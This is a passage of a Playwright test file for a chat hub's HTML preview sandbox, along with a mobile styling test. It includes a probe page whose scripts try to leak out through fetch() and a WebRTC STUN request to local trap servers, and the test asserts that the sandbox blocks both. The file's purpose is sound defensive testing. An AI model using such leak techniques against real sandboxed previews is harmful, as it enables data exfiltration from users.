      fetch("http://127.0.0.1:${trapPort}/script-fetch").catch(() => {});
      try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${stunPort}" }] }); pc.createDataChannel("x"); pc.createOffer().then(offer => pc.setLocalDescription(offer)); } catch {}
    </script>
  </body></html>`;

  const root = await mkdtemp(path.join(os.tmpdir(), "html-preview-scripts-"));
  const stateDir = path.join(root, "hub");
  const ws = path.join(root, "workspace");
  await mkdir(ws, { recursive: true });
  await writeFile(path.join(ws, "probe.html"), probeHtml);
  await writeFile(path.join(ws, "preview-demo.html"), WORKSPACE_HTML);

  const botState = path.join(stateDir, "bots", "bot_ws");
  await mkdir(botState, { recursive: true });
  await writeFile(path.join(botState, "config.json"), JSON.stringify({ workspacePath: ws }));

  const hub = await HubServer.start({ stateDir, clientDir: path.resolve("dist") });
  (hub as unknown as { botManager: unknown }).botManager = {
    owns: async (id: string) => id === "bot_ws",
    beginShutdown: () => {},
    close: async () => {},
    shutdownComplete: true,
  };
  await hub.store.db.run(
    "INSERT INTO bots(id,name,secret_hash,engine,online) VALUES('bot_ws','Designer',?,'claude',1)",
    [hashSecret(randomBytes(16).toString("hex"))],
  );
  const conv = await hub.store.createConversation("owner", ["bot_ws"], "HTML 脚本开关", "ws_html_scripts");

  try {
    await pairClient(page, hub);
    await selectConversation(page, conv.title);
    await page.evaluate(() => {
      const reports: string[] = [];
      (window as unknown as { probeReports: string[] }).probeReports = reports;
      addEventListener("message", event => { if (event.data?.tag === "probe") reports.push(String(event.data.via)); });
    });
    const reports = () => page.evaluate(() => (window as unknown as { probeReports: string[] }).probeReports.slice());

    await openFilesTab(page);
    const panel = page.locator("aside.workspace-files-panel");
    await expect(panel).toBeVisible();
    const bar = panel.locator(".wf-preview-bar");
    const frame = panel.locator("iframe.html-preview-frame");
    const runScripts = bar.getByRole("button", { name: "运行脚本", exact: true });
    const openFile = async (name: string) => {
      if (await bar.isVisible()) await bar.getByRole("button", { name: "返回目录", exact: true }).click();
      await panel.locator(".wf-row", { hasText: name }).locator(".wf-row-main").click();
    };

    // Static: no <script>, inline handler or javascript: URL runs, and nothing leaves.
    await openFile("probe.html");
    await expect(frame).toHaveAttribute("sandbox", "");
    await expect(frame).not.toHaveAttribute("src");
    await expect(runScripts).toHaveAttribute("aria-pressed", "false");
    await expect(staticFrame(panel).locator("#marker")).toHaveText("static");
    await staticFrame(panel).locator("#js-link").click();
    await page.waitForTimeout(800);
    await expect(staticFrame(panel).locator("#marker")).toHaveText("static");
    expect(await reports()).toEqual([]);
    expect(trapHits).toBe(0);
    expect(stunPackets).toBe(0);

    // 运行脚本 runs them through the relay, after the lockdown bootstrap removed WebRTC.
    await runScripts.click();
    await expect(runScripts).toHaveAttribute("aria-pressed", "true");
    await expect(frame).toHaveAttribute("sandbox", "allow-scripts");
    await expect(frame).toHaveAttribute("src", /\/html-preview-sandbox\.html$/);
    await expect(guestFrame(panel).locator("#marker")).toHaveText("ran:undefined");
    await expect.poll(reports).toEqual(expect.arrayContaining(["script", "body-onload", "img-onerror"]));
    await page.waitForTimeout(1000);
    expect(trapHits).toBe(0);
    expect(stunPackets).toBe(0);

    // Another file starts static, and so does coming back to this one.
    await openFile("preview-demo.html");
    await expect(frame).toHaveAttribute("sandbox", "");
    await expect(runScripts).toHaveAttribute("aria-pressed", "false");
    await expect(staticFrame(panel).getByRole("heading", { name: "工作区 HTML 实时预览", exact: true })).toBeVisible();
    const reportCount = (await reports()).length;
    await openFile("probe.html");
    await expect(frame).toHaveAttribute("sandbox", "");
    await expect(runScripts).toHaveAttribute("aria-pressed", "false");
    await expect(staticFrame(panel).locator("#marker")).toHaveText("static");
    await page.waitForTimeout(500);
    expect(await reports()).toHaveLength(reportCount);
  } finally {
    await page.close();
    await hub.close();
    await new Promise<void>(resolve => trap.close(() => resolve()));
    stunTrap.close();
    await rm(root, { recursive: true, force: true });
  }
});

test("mobile HTML preview keeps WorkspaceFilesPanel stage borders intact and pads truncated preview notes in modals", async ({ page }, info) => {
  await page.setViewportSize({ width: 390, height: 844 });
  const root = await mkdtemp(path.join(os.tmpdir(), "html-preview-mobile-css-"));
  const stateDir = path.join(root, "hub");
  const ws = path.join(root, "workspace");
  await mkdir(ws, { recursive: true });
  await writeFile(path.join(ws, "preview-demo.html"), WORKSPACE_HTML);

  const botState = path.join(stateDir, "bots", "bot_ws");
  await mkdir(botState, { recursive: true });
  await writeFile(path.join(botState, "config.json"), JSON.stringify({ workspacePath: ws }));

  const hub = await HubServer.start({ stateDir, clientDir: path.resolve("dist") });
  (hub as unknown as { botManager: unknown }).botManager = {
    owns: async (id: string) => id === "bot_ws",
    beginShutdown: () => {},
    close: async () => {},
    shutdownComplete: true,
  };
  await hub.store.db.run(
    "INSERT INTO bots(id,name,secret_hash,engine,online) VALUES('bot_ws','Designer',?,'claude',1)",
    [hashSecret(randomBytes(16).toString("hex"))],
  );
  const conv = await hub.store.createConversation("owner", ["bot_ws"], "移动端 HTML 样式测试", "mobile_html_css");

  // Create a >1 MB HTML attachment so the chat preview modal renders the truncated note.
  const largeHtml = `<!doctype html><html><head><title>Large</title></head><body><h1>大文件预览</h1><p>${"A".repeat(1024 * 1024 + 2048)}</p></body></html>`;
  const largeBytes = Buffer.from(largeHtml, "utf8");
  const attachmentId = await hub.attachments.importForBot(
    "bot_ws",
    { conversationId: conv.id, name: "large-report.html", size: largeBytes.length, mime: "text/html", sha256: createHash("sha256").update(largeBytes).digest("hex") },
    largeBytes,
  );
  await hub.store.publishBotMessage("bot_ws", {
    conversationId: conv.id,
    blocks: [{ type: "file", attachmentId, name: "large-report.html", mime: "text/html", size: largeBytes.length }],
    status: "complete",
  });

  try {
    await pairClient(page, hub);
    await enterMobileChat(page, conv.title);

    // 1. Mobile modal preview of >1 MB HTML pads .html-preview-note horizontally and keeps full-bleed stage.
    await page.getByRole("region", { name: "large-report.html", exact: true }).getByRole("button", { name: /^预览(?: |$)/ }).click();
    const dialog = previewDialog(page);
    await expect(dialog).toBeVisible();
    const note = dialog.locator(".html-preview-note");
    await expect(note).toBeVisible();
    const notePadding = await note.evaluate(el => {
      const style = getComputedStyle(el);
      return { left: style.paddingLeft, right: style.paddingRight };
    });
    expect(notePadding).toEqual({ left: "12px", right: "12px" });
    const modalStageBorders = await dialog.locator(".html-preview-stage").evaluate(el => {
      const style = getComputedStyle(el);
      return {
        top: style.borderTopWidth,
        right: style.borderRightWidth,
        bottom: style.borderBottomWidth,
        left: style.borderLeftWidth,
        radius: style.borderTopLeftRadius,
      };
    });
    expect(modalStageBorders).toEqual({ top: "1px", right: "0px", bottom: "0px", left: "0px", radius: "0px" });
    await page.screenshot({ path: info.outputPath("mobile-truncated-html-modal.png"), animations: "disabled" });
    await dialog.getByRole("button", { name: "关闭", exact: true }).click();
    await expect(dialog).toHaveCount(0);

    // 2. Mobile WorkspaceFilesPanel HTML stage retains its full 4-sided card border and rounded corners.
    const header = page.locator(".conversation-header:visible");
    await header.getByRole("button", { name: "更多聊天操作", exact: true }).click();
    const actions = page.getByRole("dialog", { name: "聊天操作", exact: true });
    await actions.getByRole("button", { name: "工作区文件", exact: true }).click();
    const panel = page.locator("aside.workspace-files-panel.workspace-files-phone");
    await expect(panel).toBeVisible();
    await panel.locator(".wf-row", { hasText: "preview-demo.html" }).locator(".wf-row-main").click();
    await expect(staticFrame(panel).getByRole("heading", { name: "工作区 HTML 实时预览", exact: true })).toBeVisible();

    const wsStageBorders = await panel.locator(".html-preview-stage").evaluate(el => {
      const style = getComputedStyle(el);
      return {
        top: style.borderTopWidth,
        right: style.borderRightWidth,
        bottom: style.borderBottomWidth,
        left: style.borderLeftWidth,
        radius: style.borderTopLeftRadius,
      };
    });
    expect(wsStageBorders.top).toBe("1px");
    expect(wsStageBorders.right).toBe("1px");
    expect(wsStageBorders.bottom).toBe("1px");
    expect(wsStageBorders.left).toBe("1px");
    expect(wsStageBorders.radius).not.toBe("0px");
    await page.screenshot({ path: info.outputPath("mobile-workspace-html-preview.png"), animations: "disabled" });
  } finally {
    await page.close();
    await hub.close();
    await rm(root, { recursive: true, force: true });
  }
});
